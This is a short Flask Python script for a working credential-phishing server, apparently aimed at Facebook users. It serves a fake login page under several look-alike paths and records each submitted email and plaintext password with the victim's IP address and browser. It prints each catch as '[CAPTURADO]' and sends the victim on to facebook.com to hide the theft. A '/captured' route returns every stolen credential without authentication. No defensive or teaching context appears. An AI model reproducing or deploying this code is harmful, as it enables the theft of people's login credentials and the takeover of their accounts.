from flask import Flask, render_template, request, jsonify
from datetime import datetime
import json
import os

app = Flask(__name__)

CREDENTIALS_FILE = 'credentials.json'

@app.route('/')
def index():
    return render_template('login.html')

@app.route('/login.php')
def login_page():
    return render_template('login.html')

@app.route('/index.php')
def index_php():
    return render_template('login.html')

@app.route('/login', methods=['POST'])
def login():
    email = request.form.get('email')
    password = request.form.get('password')
    
    credential_data = {
        'email': email,
        'password': password,
        'timestamp': datetime.now().strftime('%Y-%m-%d %H:%M:%S'),
        'ip': request.remote_addr,
        'user_agent': request.headers.get('User-Agent')
    }
    
    credentials = []
    if os.path.exists(CREDENTIALS_FILE):
        with open(CREDENTIALS_FILE, 'r') as f:
            try:
                credentials = json.load(f)
            except:
                credentials = []
    
    credentials.append(credential_data)
    
    with open(CREDENTIALS_FILE, 'w') as f:
        json.dump(credentials, f, indent=4)
    
    print(f"[CAPTURADO] Email: {email} | Password: {password}")
    
    return jsonify({'success': True, 'redirect': 'https://www.facebook.com'})

@app.route('/captured')
def captured():
    if os.path.exists(CREDENTIALS_FILE):
        with open(CREDENTIALS_FILE, 'r') as f:
            try:
                credentials = json.load(f)
                return jsonify(credentials)
            except:
                return jsonify([])
    return jsonify([])

if __name__ == '__main__':
    app.run(debug=True, host='0.0.0.0', port=5000)
